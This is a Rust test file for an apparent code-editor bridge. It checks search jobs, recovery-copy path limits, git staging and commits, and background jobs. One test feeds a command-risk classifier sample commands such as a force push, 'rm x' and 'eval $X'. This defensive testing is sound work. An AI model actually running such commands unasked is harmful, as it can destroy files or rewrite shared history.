        let found = batch["matches"].as_array().unwrap();
        assert!(found.len() <= max);
        matches.extend(found.iter().cloned());
        if batch["done"] == true {
            return (matches, batch["truncated"] == true, polls);
        }
        assert_eq!(batch["truncated"], false);
        assert!(started.elapsed() < PROMPT, "the search never ended");
        std::thread::yield_now();
    }
    unreachable!()
}

/// A search job hands its matches over in batches and, put together, they are the one-shot
/// search's answer: same order, previews, replacement text and cap. The poll that ends it
/// forgets it.
#[test]
fn a_search_job_streams_the_one_shot_answer() {
    let _s = serial();
    let names: Vec<String> = (0..120)
        .map(|i| format!("d{}/f{i:03}.txt", i % 7))
        .collect();
    let files: Vec<(&str, &str)> = names
        .iter()
        .map(|n| (n.as_str(), "a needle here\nno match\nneedle and needle\n"))
        .collect();
    let p = Project::new(&files);
    let request = json!({"query": {"pattern": "needle"}, "replacement": "pin"});
    let whole = send(SEARCH, p.id, 0, request.clone()).json();
    assert_eq!(whole["matches"].as_array().unwrap().len(), 360);
    let started = send(SEARCH_START, p.id, 0, request);
    assert_eq!(started.status, OK);
    let search = started.json()["search"].as_u64().unwrap();
    let (matches, truncated, polls) = poll_to_end(p.id, search, 50);
    assert!(polls >= 8);
    assert!(!truncated);
    assert_eq!(Value::Array(matches), whole["matches"]);
    assert_eq!(whole["matches"][0]["replacement"], "pin");
    // Ended and handed over: forgotten. Stopping it again is not an error.
    let gone = send(SEARCH_POLL, p.id, 0, json!({"search": search}));
    assert_eq!(
        (gone.status, &gone.json()["code"]),
        (HANDLE, &json!("noSearch"))
    );
    assert_eq!(
        send(SEARCH_STOP, p.id, 0, json!({"search": search})).status,
        OK
    );
    // The cap ends a job truncated.
    let capped = json!({"query": {"pattern": "needle"}, "maxMatches": 3});
    let search = send(SEARCH_START, p.id, 0, capped).json()["search"]
        .as_u64()
        .unwrap();
    let (matches, truncated, _) = poll_to_end(p.id, search, 500);
    assert_eq!((matches.len(), truncated), (3, true));
    assert_eq!(
        matches[..],
        whole["matches"].as_array().unwrap()[..3]
            .iter()
            .map(|m| {
                let mut m = m.clone();
                m.as_object_mut().unwrap().remove("replacement");
                m
            })
            .collect::<Vec<_>>()[..]
    );
}

/// What a search job refuses, and how it is stopped.
#[test]
fn search_jobs_check_their_input_and_stop() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "needle\n")]);
    let code = |out: &Out| out.json()["code"].as_str().unwrap().to_string();
    let bad = send(SEARCH_START, p.id, 0, json!({"query": {"pattern": ""}}));
    assert_eq!((bad.status, code(&bad).as_str()), (INVALID, "badPattern"));
    let bad = json!({"query": {"pattern": "x", "include": ["{"]}});
    let bad = send(SEARCH_START, p.id, 0, bad);
    assert_eq!((bad.status, code(&bad).as_str()), (INVALID, "badGlob"));
    let bad = json!({"query": {"pattern": "x"}, "maxMatches": 0});
    let bad = send(SEARCH_START, p.id, 0, bad);
    assert_eq!((bad.status, code(&bad).as_str()), (INVALID, "badRequest"));
    let long = json!({"query": {"pattern": "x"}, "replacement": "r".repeat((64 << 10) + 1)});
    assert_eq!(send(SEARCH_START, p.id, 0, long).status, LIMIT);
    assert_eq!(
        send(SEARCH_START, 999_999, 0, json!({"query": {"pattern": "x"}})).status,
        HANDLE
    );
    let start = || {
        let out = send(
            SEARCH_START,
            p.id,
            0,
            json!({"query": {"pattern": "needle"}}),
        );
        assert_eq!(out.status, OK);
        out.json()["search"].as_u64().unwrap()
    };
    let search = start();
    for max in [0, 2001] {
        let bad = send(SEARCH_POLL, p.id, 0, json!({"search": search, "max": max}));
        assert_eq!((bad.status, code(&bad).as_str()), (INVALID, "badRequest"));
    }
    let bad = send(SEARCH_POLL, p.id, 0, json!({"search": search, "extra": 1}));
    assert_eq!(bad.status, INVALID);
    // Stopped: gone at once, whatever it had found.
    assert_eq!(
        send(SEARCH_STOP, p.id, 0, json!({"search": search})).status,
        OK
    );
    let gone = send(SEARCH_POLL, p.id, 0, json!({"search": search}));
    assert_eq!((gone.status, code(&gone).as_str()), (HANDLE, "noSearch"));
    // A job belongs to its project: another project cannot poll it, and closing the project
    // ends it.
    let other = Project::new(&[("b.txt", "needle\n")]);
    let search = start();
    let foreign = send(SEARCH_POLL, other.id, 0, json!({"search": search}));
    assert_eq!(foreign.status, HANDLE);
    assert_eq!(call(CLOSE_PROJECT, p.id, 0, &[]).status, OK);
    assert_eq!(
        send(SEARCH_POLL, p.id, 0, json!({"search": search})).status,
        HANDLE
    );
    assert_eq!(
        send(SEARCH_STOP, p.id, 0, json!({"search": search})).status,
        HANDLE
    );
}

/// `SE_SAVE_COPY` writes a buffer's unsaved text into the recovery folder named when the
/// project was opened, and nowhere else, with the project free meanwhile; the buffer stays
/// unsaved and on its own file.
#[test]
fn a_copy_goes_to_the_projects_recovery_folder_only() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "one\n")]);
    let other = Project::new(&[("b.txt", "two\n")]);
    let (a, rev) = p.open("a.txt");
    let edit = json!({"buffer": a, "edits": [insert((0, 0), "kept ")]});
    let rev = {
        let out = send(EDIT, p.id, rev, edit);
        assert_eq!(out.status, OK);
        out.revision
    };
    let out_dir = p.dir.path().join("recovery");
    let dest = out_dir.join("a.txt");
    let request = json!({"buffer": a, "path": dest});
    // The folder does not exist yet: nothing is made for the host.
    assert_eq!(send(SAVE_COPY, p.id, 0, request.clone()).status, IO);
    fs::create_dir(&out_dir).unwrap();
    let copying = held_at("copy", SAVE_COPY, p.id, 0, request.clone());
    let edit = json!({"buffer": a, "edits": [insert((0, 0), "later ")]});
    let later = promptly(EDIT, p.id, rev, edit);
    assert_eq!(later.status, OK);
    let copied = copying.finish();
    assert_eq!((copied.status, copied.revision), (OK, rev));
    assert!(copied.bytes.is_empty());
    assert_eq!(fs::read(&dest).unwrap(), b"kept one\n");
    let info = send(INFO, p.id, 0, json!({"buffer": a})).json();
    assert_eq!(
        (&info["dirty"], &info["path"]),
        (&json!(true), &json!("a.txt"))
    );
    assert_eq!(info["revision"], later.revision);
    assert_eq!(fs::read(p.root().join("a.txt")).unwrap(), b"one\n");
    // Refused everywhere else: this project, another open one, its recovery folder, the
    // trash, any other folder of the app, and a relative path. The message never repeats
    // the path.
    fs::create_dir(other.dir.path().join("recovery")).unwrap();
    for (path, code) in [
        (p.root().join("copy.txt"), "escapes"),
        (other.root().join("copy.txt"), "escapes"),
        (other.dir.path().join("recovery/copy.txt"), "escapes"),
        (p.dir.path().join("trash/copy.txt"), "escapes"),
        (p.dir.path().join("copy.txt"), "escapes"),
        (std::path::PathBuf::from("recovery/copy.txt"), "badPath"),
    ] {
        let out = send(SAVE_COPY, p.id, 0, json!({"buffer": a, "path": path}));
        assert_eq!(out.status, INVALID, "{path:?}");
        assert_eq!(out.json()["code"], code, "{path:?}");
        assert!(!out.json()["message"].as_str().unwrap().contains("copy.txt"));
        assert!(!path.exists(), "{path:?} was written");
    }
    let bad = send(SAVE_COPY, p.id, 0, json!({"buffer": a, "path": 7}));
    assert_eq!(
        (bad.status, &bad.json()["code"]),
        (INVALID, &json!("badRequest"))
    );
    let unknown = send(SAVE_COPY, p.id, 0, json!({"buffer": 999_999, "path": dest}));
    assert_eq!(unknown.status, HANDLE);
    // A project opened without a recovery folder writes no copies; one whose recovery
    // folder is inside the project, or relative, does not open.
    let plain = TempDir::new().unwrap();
    for folder in ["root", "trash", "root/inside"] {
        fs::create_dir(plain.path().join(folder)).unwrap();
    }
    fs::write(plain.path().join("root/c.txt"), "three\n").unwrap();
    let folders = |recovery: Value| {
        let mut input = json!({
            "root": plain.path().join("root"),
            "trash": plain.path().join("trash"),
        });
        if !recovery.is_null() {
            input["recovery"] = recovery;
        }
        send(OPEN_PROJECT, 0, 0, input)
    };
    for recovery in [json!(plain.path().join("root/inside")), json!("recovery")] {
        let refused = folders(recovery);
        assert_eq!(refused.status, INVALID);
        assert_eq!(refused.json()["code"], "badProject");
    }
    let opened = folders(Value::Null);
    assert_eq!(opened.status, OK);
    let c = send(OPEN_FILE, opened.project, 0, json!({"path": "c.txt"})).json()["buffer"]
        .as_u64()
        .unwrap();
    let path = plain.path().join("trash/copy.txt");
    let none = send(
        SAVE_COPY,
        opened.project,
        0,
        json!({"buffer": c, "path": path}),
    );
    assert_eq!(
        (none.status, &none.json()["code"]),
        (INVALID, &json!("badPath"))
    );
    assert!(!path.exists());
    assert_eq!(call(CLOSE_PROJECT, opened.project, 0, &[]).status, OK);
}

/// A rescan made while a save is between its write and its commit does not report that save
/// (the saved file, or its temporary file) as a change from outside.
#[test]
fn a_rescan_during_a_save_does_not_report_the_save() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "one\n"), ("b.txt", "two\n")]);
    let dirs = json!({"dirs": [""]});
    assert_eq!(send(RESCAN, p.id, 0, dirs.clone()).json(), json!([]));
    let (a, mut rev) = p.open("a.txt");
    for step in ["save-temp", "saved"] {
        let edit = json!({"buffer": a, "edits": [insert((0, 0), "a longer line\n")]});
        let edited = send(EDIT, p.id, rev, edit);
        assert_eq!(edited.status, OK);
        rev = edited.revision;
        let saving = held_at(step, SAVE, p.id, 0, json!({"buffer": a}));
        let during = promptly(RESCAN, p.id, 0, dirs.clone());
        assert_eq!((during.status, during.json()), (OK, json!([])), "{step}");
        assert_eq!(saving.finish().json()["dirty"], false);
        assert_eq!(
            send(RESCAN, p.id, 0, dirs.clone()).json(),
            json!([]),
            "{step}"
        );
    }
    // A real change from outside is still reported, during a save of another file too.
    let saving = {
        let edit = json!({"buffer": a, "edits": [insert((0, 0), "x")]});
        assert_eq!(send(EDIT, p.id, rev, edit).status, OK);
        held_at("saved", SAVE, p.id, 0, json!({"buffer": a}))
    };
    fs::write(p.root().join("b.txt"), "two, changed outside\n").unwrap();
    assert_eq!(
        promptly(RESCAN, p.id, 0, dirs).json(),
        json!([{"kind": "modified", "path": "b.txt"}])
    );
    saving.finish();
}

/// `SE_EDIT`, `SE_UNDO` and `SE_REDO` answer as `SE_COMMAND` does, and `SE_REPLACE_ALL` names
/// the changed lines of each open file, so a host redraws those lines and places the caret
/// without fetching everything again.
#[test]
fn edits_undo_redo_and_replace_report_what_changed() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "zero\none\ntwo\n"), ("closed.txt", "one\n")]);
    let (a, rev) = p.open("a.txt");
    let edit = json!({"buffer": a, "edits": [insert((1, 3), "!\nmore")], "origin": "senko"});
    let edited = send(EDIT, p.id, rev, edit);
    assert_eq!(edited.status, OK);
    assert_eq!(
        edited.json(),
        json!({
            "revision": 1,
            "selections": [{"anchor": {"line": 2, "col": 4}, "head": {"line": 2, "col": 4}}],
            "changed": {"first": 1, "removed": 1, "inserted": 2},
        })
    );
    assert_eq!(edited.revision, 1);
    let undone = send(UNDO, p.id, 1, json!({"buffer": a}));
    assert_eq!(
        undone.json(),
        json!({
            "revision": 2,
            "selections": [{"anchor": {"line": 1, "col": 3}, "head": {"line": 1, "col": 3}}],
            "changed": {"first": 1, "removed": 2, "inserted": 1},
        })
    );
    let redone = send(REDO, p.id, 2, json!({"buffer": a}));
    assert_eq!(redone.json()["revision"], 3);
    assert_eq!(
        redone.json()["changed"],
        json!({"first": 1, "removed": 1, "inserted": 2})
    );
    assert_eq!(
        redone.json()["selections"][0]["head"],
        json!({"line": 2, "col": 4})
    );
    // A stale call still answers with its failure and the current revision.
    let stale = send(UNDO, p.id, 1, json!({"buffer": a}));
    assert_eq!((stale.status, stale.revision), (STALE, 3));
    assert_eq!(stale.json()["code"], "stale");
    let replace = json!({
        "query": {"pattern": "one"},
        "replacement": "1",
        "files": ["a.txt", "closed.txt"],
    });
    let replaced = send(REPLACE_ALL, p.id, 0, replace);
    assert_eq!(
        replaced.json(),
        json!([
            {
                "path": "a.txt",
                "revision": 4,
                "buffer": a,
                "changed": {"first": 1, "removed": 1, "inserted": 1},
            },
            {"path": "closed.txt", "revision": 0},
        ])
    );
}

// SE_TEXT_DIFF and SE_CLASSIFY_COMMAND need no project.

#[test]
fn classify_without_project_is_ok() {
    let _g = serial();
    let out = send(
        CLASSIFY_COMMAND,
        0,
        0,
        json!({"command": "git push --force"}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json(), json!({"risks": ["rewriteHistory"]}));
    let out = send(CLASSIFY_COMMAND, 0, 0, json!({"command": "npm test"}));
    assert_eq!(out.json(), json!({"risks": []}));
    let out = send(
        CLASSIFY_COMMAND,
        0,
        0,
        json!({"command": "rm x; git commit -m y; eval $X"}),
    );
    assert_eq!(
        out.json(),
        json!({"risks": ["commit", "deleteFiles", "unparsed"]})
    );
    // Without a project a script file can't be read.
    let out = send(CLASSIFY_COMMAND, 0, 0, json!({"command": "bash build.sh"}));
    assert_eq!(out.json(), json!({"risks": ["unparsed"]}));
}

#[test]
fn classify_reads_scripts_in_the_project() {
    let _g = serial();
    let p = Project::new(&[("build.sh", "echo hi\n"), ("ship.sh", "git push\n")]);
    let out = send(
        CLASSIFY_COMMAND,
        p.id,
        0,
        json!({"command": "bash build.sh"}),
    );
    assert_eq!(out.json(), json!({"risks": []}));
    let out = send(CLASSIFY_COMMAND, p.id, 0, json!({"command": "./ship.sh"}));
    assert_eq!(out.json(), json!({"risks": ["push"]}));
    let out = send(CLASSIFY_COMMAND, 987_654, 0, json!({"command": "ls"}));
    assert_eq!(out.status, HANDLE);
}

#[test]
fn diff_without_project_is_ok() {
    let _g = serial();
    let out = send(
        TEXT_DIFF,
        0,
        0,
        json!({"old": "a\nb\nc\n", "new": "a\nB\nc\n", "context": 1}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(
        out.json(),
        json!({
            "hunks": [{"oldStart": 1, "newStart": 1, "old": ["b"], "new": ["B"], "before": ["a"], "after": ["c"]}],
            "added": 1,
            "removed": 1,
            "truncated": false,
        })
    );
    // context defaults to 3; above 10 is refused.
    let out = send(TEXT_DIFF, 0, 0, json!({"old": "a", "new": "a"}));
    assert_eq!(out.json()["hunks"], json!([]));
    let out = send(
        TEXT_DIFF,
        0,
        0,
        json!({"old": "a", "new": "b", "context": 11}),
    );
    assert_eq!(out.status, INVALID);
    assert_eq!(out.json()["code"], "badRequest");
}

#[test]
fn classify_rejects_unknown_fields() {
    let _g = serial();
    for (action, input) in [
        (CLASSIFY_COMMAND, json!({"command": "ls", "cwd": "/"})),
        (CLASSIFY_COMMAND, json!({})),
        (TEXT_DIFF, json!({"old": "", "new": "", "x": 1})),
    ] {
        let out = send(action, 0, 0, input);
        assert_eq!(out.status, INVALID);
        assert_eq!(out.json()["code"], "badRequest");
    }
}

#[test]
fn classify_rejects_oversized_input() {
    let _g = serial();
    let command = "a".repeat((64 << 10) + 1024);
    let out = send(CLASSIFY_COMMAND, 0, 0, json!({ "command": command }));
    assert_eq!(out.status, LIMIT);
    assert_eq!(out.json()["code"], "limit");
    // Just under the input limit the classifier answers itself: over MAX_COMMAND_BYTES is unparsed.
    let command = "a".repeat((64 << 10) + 10);
    let out = send(CLASSIFY_COMMAND, 0, 0, json!({ "command": command }));
    assert_eq!(out.status, OK);
    assert_eq!(out.json(), json!({"risks": ["unparsed"]}));
    let old = "a\n".repeat(((4 << 20) + 2048) / 2);
    let out = send(TEXT_DIFF, 0, 0, json!({"old": old, "new": ""}));
    assert_eq!(out.status, LIMIT);
    assert_eq!(out.json()["code"], "limit");
}

/// A request each git action accepts.
fn git_requests() -> [(u32, Value); 11] {
    [
        (GIT_STATUS, json!({})),
        (GIT_DIFF, json!({"path": "a.txt", "staged": false})),
        (GIT_STAGE, json!({"path": "a.txt"})),
        (GIT_UNSTAGE, json!({"path": "a.txt", "hunks": []})),
        (
            GIT_COMMIT,
            json!({"message": "m", "author": {"name": "Ada", "email": "ada@example.com"}}),
        ),
        (GIT_BRANCHES, json!({})),
        (
            GIT_BRANCH_CREATE,
            json!({"name": "feature", "checkout": false}),
        ),
        (GIT_CHECKOUT, json!({"ref": "main"})),
        (GIT_STASH, json!({"op": "list"})),
        (GIT_LOG, json!({"skip": 0, "limit": 10})),
        (GIT_REMOTES, json!({})),
    ]
}

/// A project holding a repository on `main` with `a.txt` committed, then changed, and an
/// untracked `new.txt`.
fn git_project() -> Project {
    let project = Project::new(&[("a.txt", "one\n")]);
    let mut opts = git2::RepositoryInitOptions::new();
    opts.initial_head("main");
    let repo = git2::Repository::init_opts(project.root(), &opts).unwrap();
    let mut index = repo.index().unwrap();
    index.add_path(Path::new("a.txt")).unwrap();
    index.write().unwrap();
    let tree = repo.find_tree(index.write_tree().unwrap()).unwrap();
    let sig = git2::Signature::now("Test", "test@example.com").unwrap();
    repo.commit(Some("HEAD"), &sig, &sig, "init", &tree, &[])
        .unwrap();
    fs::write(project.root().join("a.txt"), "two\n").unwrap();
    fs::write(project.root().join("new.txt"), "new\n").unwrap();
    project
}

const GIT_INIT: u32 = 122;

/// SE_GIT_INIT makes a plain project folder a repository on `main` with every file untracked,
/// and leaves a folder that already has a `.git` alone.
#[test]
fn init_makes_the_project_a_repository() {
    let _g = serial();
    let project = Project::new(&[("a.txt", "one\n")]);
    let out = send(GIT_STATUS, project.id, 0, json!({}));
    assert_eq!(out.status, INVALID, "a folder with no repository");
    let out = send(GIT_INIT, project.id, 0, json!({}));
    assert_eq!(out.status, OK, "{}", out.json());
    let status = out.json();
    assert_eq!(status["branch"], "main", "{status}");
    assert_eq!(status["files"][0]["path"], "a.txt", "{status}");
    assert_eq!(status["files"][0]["worktree"], "untracked", "{status}");
    assert!(project.root().join(".git/HEAD").is_file());
    let out = send(GIT_STATUS, project.id, 0, json!({}));
    assert_eq!(out.status, OK, "the status reads the new repository");
    let out = send(GIT_INIT, project.id, 0, json!({}));
    assert_eq!(out.status, INVALID, "a second init is refused");
    assert_eq!(out.json()["code"], "badRequest");
}

#[test]
fn git_actions_need_a_project() {
    let _g = serial();
    for (action, input) in git_requests() {
        let out = send(action, 0, 0, input.clone());
        assert_eq!(out.status, HANDLE, "action {action} with project 0");
        let out = send(action, u64::MAX, 0, input);
        assert_eq!(
            out.status, HANDLE,
            "action {action} with an unknown project"
        );
    }
    // A project that is not a repository: "notRepo" from every action.
    let project = Project::new(&[("a.txt", "one\n")]);
    for (action, input) in git_requests() {
        let out = send(action, project.id, 0, input);
        assert_eq!(out.status, INVALID, "action {action}");
        assert_eq!(out.json()["code"], "notRepo", "action {action}");
    }
}

#[test]
fn git_status_json_shape() {
    let _g = serial();
    let project = git_project();
    let out = send(GIT_STATUS, project.id, 0, json!({}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let status = out.json();
    assert_eq!(status["branch"], "main");
    assert_eq!(status["head"].as_str().unwrap().len(), 40);
    assert_eq!(status["upstream"], Value::Null);
    assert_eq!(
        (status["ahead"].as_u64(), status["behind"].as_u64()),
        (Some(0), Some(0))
    );
    assert_eq!(
        (status["shallow"].as_bool(), status["merging"].as_bool()),
        (Some(false), Some(false))
    );
    assert_eq!(status["truncated"], false);
    assert_eq!(
        status["files"],
        json!([
            {"path": "a.txt", "index": "none", "worktree": "modified", "conflicted": false},
            {"path": "new.txt", "index": "none", "worktree": "untracked", "conflicted": false},
        ])
    );

    // Diff, stage a hunk, commit, log: the shapes later tasks read.
    let out = send(
        GIT_DIFF,
        project.id,
        0,
        json!({"path": "a.txt", "staged": false}),
    );
    assert_eq!(out.status, OK);
    let diff = out.json();
    assert_eq!(
        (
            diff["path"].as_str(),
            diff["binary"].as_bool(),
            diff["truncated"].as_bool()
        ),
        (Some("a.txt"), Some(false), Some(false))
    );
    let hunk = &diff["hunks"][0];
    assert_eq!(hunk["header"], "@@ -1 +1 @@");
    assert_eq!(
        (
            hunk["oldStart"].as_u64(),
            hunk["oldLines"].as_u64(),
            hunk["newStart"].as_u64(),
            hunk["newLines"].as_u64()
        ),
        (Some(1), Some(1), Some(1), Some(1))
    );
    assert_eq!(
        hunk["lines"],
        json!([{"kind": "-", "text": "one", "old": 1, "new": null}, {"kind": "+", "text": "two", "old": null, "new": 1}])
    );
    let id = hunk["id"].as_str().unwrap().to_string();
    let out = send(
        GIT_STAGE,
        project.id,
        0,
        json!({"path": "a.txt", "hunks": [id]}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json()["files"][0]["index"], "modified");
    let out = send(
        GIT_STAGE,
        project.id,
        0,
        json!({"path": "a.txt", "hunks": [id]}),
    );
    assert_eq!(out.status, INVALID);
    assert_eq!(out.json()["code"], "staleHunk");
    let author = json!({"name": "Ada", "email": "ada@example.com"});
    let out = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Two", "author": author}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let oid = out.json()["oid"].as_str().unwrap().to_string();
    let out = send(GIT_LOG, project.id, 0, json!({"skip": 0, "limit": 1}));
    let log = out.json();
    assert_eq!(log[0]["oid"], oid.as_str());
    assert_eq!(log[0]["author"], "Ada <ada@example.com>");
    assert_eq!(log[0]["summary"], "Two");
    assert!(log[0]["time"].as_i64().unwrap() > 0);
    assert_eq!(log[0]["parents"].as_array().unwrap().len(), 1);

    // Branches, stash list, remotes.
    let out = send(
        GIT_BRANCH_CREATE,
        project.id,
        0,
        json!({"name": "feature", "checkout": true}),
    );
    assert_eq!(out.json()["branch"], "feature");
    let out = send(GIT_BRANCHES, project.id, 0, json!({}));
    assert_eq!(
        out.json(),
        json!([
            {"name": "feature", "current": true, "upstream": null, "ahead": 0, "behind": 0, "remote": false},
            {"name": "main", "current": false, "upstream": null, "ahead": 0, "behind": 0, "remote": false},
        ])
    );
    let out = send(GIT_STASH, project.id, 0, json!({"op": "list"}));
    assert_eq!(out.json(), json!([]));
    git2::Repository::open(project.root())
        .unwrap()
        .remote("origin", "https://u:p@github.com/o/r.git")
        .unwrap();
    let out = send(GIT_REMOTES, project.id, 0, json!({}));
    assert_eq!(
        out.json(),
        json!([{"name": "origin", "url": "https://github.com/o/r.git", "host": "github.com", "kind": "https", "source": "repoConfig"}])
    );

    // Refusals carry their code, and paths in "detail".
    fs::write(project.root().join("a.txt"), "local\n").unwrap();
    let out = send(GIT_CHECKOUT, project.id, 0, json!({"ref": "main"}));
    assert_eq!(out.status, OK, "same commit: the change comes along");
    let (buffer, revision) = project.open("a.txt");
    send(
        EDIT,
        project.id,
        revision,
        json!({"buffer": buffer, "edits": [insert((0, 0), "x")]}),
    );
    let out = send(GIT_CHECKOUT, project.id, 0, json!({"ref": "feature"}));
    assert_eq!(out.status, INVALID);
    let body = out.json();
    assert_eq!(body["code"], "dirty");
    assert_eq!(body["detail"], json!({"paths": ["a.txt"]}));
    for (action, input) in [
        (GIT_STATUS, json!({"x": 1})),
        (GIT_DIFF, json!({"path": "a.txt"})),
        (GIT_STASH, json!({"op": "nuke"})),
        (GIT_LOG, json!({"skip": 0, "limit": 0})),
        (
            GIT_COMMIT,
            json!({"message": "m", "author": {"name": "Ada"}}),
        ),
    ] {
        let out = send(action, project.id, 0, input);
        assert_eq!(out.status, INVALID, "action {action}");
        assert_eq!(out.json()["code"], "badRequest", "action {action}");
    }
}

/// Task 10 (agent commit cards): SE_GIT_COMMIT's dryRun answers the tree, parents and files and
/// commits nothing; expectTree / expectParents commit only for exactly what was shown, else
/// SE_INVALID "stale"; a malformed id is "badRequest"; dryRun with an expectation is refused.
#[test]
fn git_commit_dry_run_and_expect_tree() {
    let _g = serial();
    let project = git_project();
    let author = json!({"name": "Ada", "email": "ada@example.com"});
    let head = send(GIT_STATUS, project.id, 0, json!({})).json()["head"]
        .as_str()
        .unwrap()
        .to_string();
    let out = send(GIT_STAGE, project.id, 0, json!({"path": "a.txt"}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let out = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Two", "author": author, "dryRun": true}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let preview = out.json();
    let tree = preview["tree"].as_str().unwrap().to_string();
    assert_eq!(tree.len(), 40);
    assert_eq!(preview["parents"], json!([head]));
    assert_eq!(
        preview["files"],
        json!([{"path": "a.txt", "change": "modified"}])
    );
    assert_eq!(preview["truncated"], false);
    let status = send(GIT_STATUS, project.id, 0, json!({})).json();
    assert_eq!(status["head"], head.as_str(), "a dry run commits nothing");

    // The index moves: the shown tree is stale and nothing is committed.
    fs::write(project.root().join("new.txt"), "new\n").unwrap();
    send(GIT_STAGE, project.id, 0, json!({"path": "new.txt"}));
    let out = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Two", "author": author, "expectTree": tree, "expectParents": [head]}),
    );
    assert_eq!(out.status, INVALID);
    assert_eq!(out.json()["code"], "stale");
    let status = send(GIT_STATUS, project.id, 0, json!({})).json();
    assert_eq!(status["head"], head.as_str());

    for bad in [
        json!({"message": "Two", "author": author, "expectTree": "xyz"}),
        json!({"message": "Two", "author": author, "expectParents": ["00"]}),
        json!({"message": "Two", "author": author, "dryRun": true, "expectTree": tree}),
    ] {
        let out = send(GIT_COMMIT, project.id, 0, bad.clone());
        assert_eq!(out.status, INVALID, "{bad}");
        assert_eq!(out.json()["code"], "badRequest", "{bad}");
    }

    // Shown again, it commits exactly that tree on that parent.
    let again = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Two", "author": author, "dryRun": true}),
    )
    .json();
    let out = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Two", "author": author, "expectTree": again["tree"], "expectParents": again["parents"]}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let oid = out.json()["oid"].as_str().unwrap().to_string();
    let repo = git2::Repository::open(project.root()).unwrap();
    let commit = repo
        .find_commit(git2::Oid::from_str(&oid).unwrap())
        .unwrap();
    assert_eq!(
        commit.tree_id().to_string(),
        again["tree"].as_str().unwrap()
    );
}

// ---- SE_CONFIGURE, jobs (SE_JOB_WAIT, SE_JOB_CANCEL) and the credential provider (Phase 4) ----

const CONFIGURE: u32 = 90;
const JOB_WAIT: u32 = 91;
const JOB_CANCEL: u32 = 92;
const PANIC: u32 = 7;

use senko_code_bridge::credentials::{
    CREDENTIAL_OUT_BYTES, HostCredentials, SE_CRED_GITHUB_TOKEN, SE_CRED_SSH_SEED,
    se_set_credential_provider,
};
use senko_code_bridge::jobs::{JobContext, MAX_JOB_OUTPUT_BYTES, MAX_JOB_WAIT_BYTES, MAX_JOBS};
use senko_code_engine::git::{Credentials, Purpose};
use senko_code_engine::progress::Progress;
use senko_code_engine::workspace::{Code, Error};
use std::time::{Duration, Instant};

#[test]
fn configure_twice_ok() {
    let _serial = serial();
    let dir = TempDir::new().unwrap();
    let state = dir.path().join("state");
    let remotes = dir.path().join("remotes");
    fs::create_dir(&state).unwrap();
    fs::create_dir(&remotes).unwrap();
    let input = json!({"stateDir": state, "testRemoteRoot": remotes});
    for _ in 0..2 {
        let out = send(CONFIGURE, 0, 0, input.clone());
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        assert!(out.bytes.is_empty());
    }
    // Without the test root, as the app sends it.
    assert_eq!(send(CONFIGURE, 0, 0, json!({"stateDir": state})).status, OK);
    for (project, input, code) in [
        (7, json!({"stateDir": state}), "badRequest"),
        (0, json!({}), "badRequest"),
        (0, json!({"stateDir": state, "other": 1}), "badRequest"),
        (0, json!({"stateDir": "relative/state"}), "badPath"),
        (
            0,
            json!({"stateDir": dir.path().join("missing")}),
            "badPath",
        ),
        (
            0,
            json!({"stateDir": state, "testRemoteRoot": "relative"}),
            "badPath",
        ),
    ] {
        let out = send(CONFIGURE, project, 0, input.clone());
        assert_eq!(out.status, INVALID, "{input}");
        assert_eq!(out.json()["code"], code, "{input}");
    }
    let big = vec![b' '; (16 << 10) + 1];
    assert_eq!(call(CONFIGURE, 0, 0, &big).status, INVALID);
}

/// A test job's id, from the real start path's `{"job":n}` answer.
fn start_job(
    project: u64,
    work: impl FnOnce(&JobContext) -> Result<Value, Error> + Send + 'static,
) -> Result<u64, u32> {
    let r = senko_code_bridge::jobs::__start_test_job(project, work);
    let bytes = if r.len == 0 {
        Vec::new()
    } else {
        // SAFETY: valid until the release below.
        unsafe { std::slice::from_raw_parts(r.data, r.len) }.to_vec()
    };
    if r.buffer != 0 {
        assert_eq!(release(r.buffer), OK);
    }
    if r.status != OK {
        return Err(r.status);
    }
    let body: Value = serde_json::from_slice(&bytes).unwrap();
    Ok(body["job"].as_u64().expect("{\"job\":n}"))
}

/// A job that runs until it is cancelled, then fails as `cancelled`.
fn until_cancelled(job: &JobContext) -> Result<Value, Error> {
    while !job.cancelled() {
        std::thread::sleep(Duration::from_millis(2));
    }
    Err(Error::refused(Code::Cancelled, "cancelled"))
}

fn wait(job: u64, after: u64, timeout_ms: u64) -> Out {
    send(
        JOB_WAIT,
        0,
        0,
        json!({"job": job, "afterSeq": after, "timeoutMs": timeout_ms}),
    )
}

/// Waits until the job is done; every update in order, the last one done.
fn drain(job: u64) -> Vec<Value> {
    let mut updates = Vec::new();
    let mut after = 0;
    let began = Instant::now();
    loop {
        assert!(began.elapsed() < Duration::from_secs(30), "job never ended");
        let out = wait(job, after, 1000);
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        let update = out.json();
        after = update["seq"].as_u64().unwrap();
        let done = update["state"] == "done";
        updates.push(update);
        if done {
            return updates;
        }
    }
}

fn cancel(job: u64) -> Out {
    send(JOB_CANCEL, 0, 0, json!({"job": job}))
}

#[test]
fn job_limit_returns_limit() {
    let _serial = serial();
    let mut ids = Vec::new();
    for _ in 0..MAX_JOBS {
        ids.push(start_job(0, until_cancelled).expect("room for a job"));
    }
    assert_eq!(start_job(0, until_cancelled), Err(LIMIT));
    for &id in &ids {
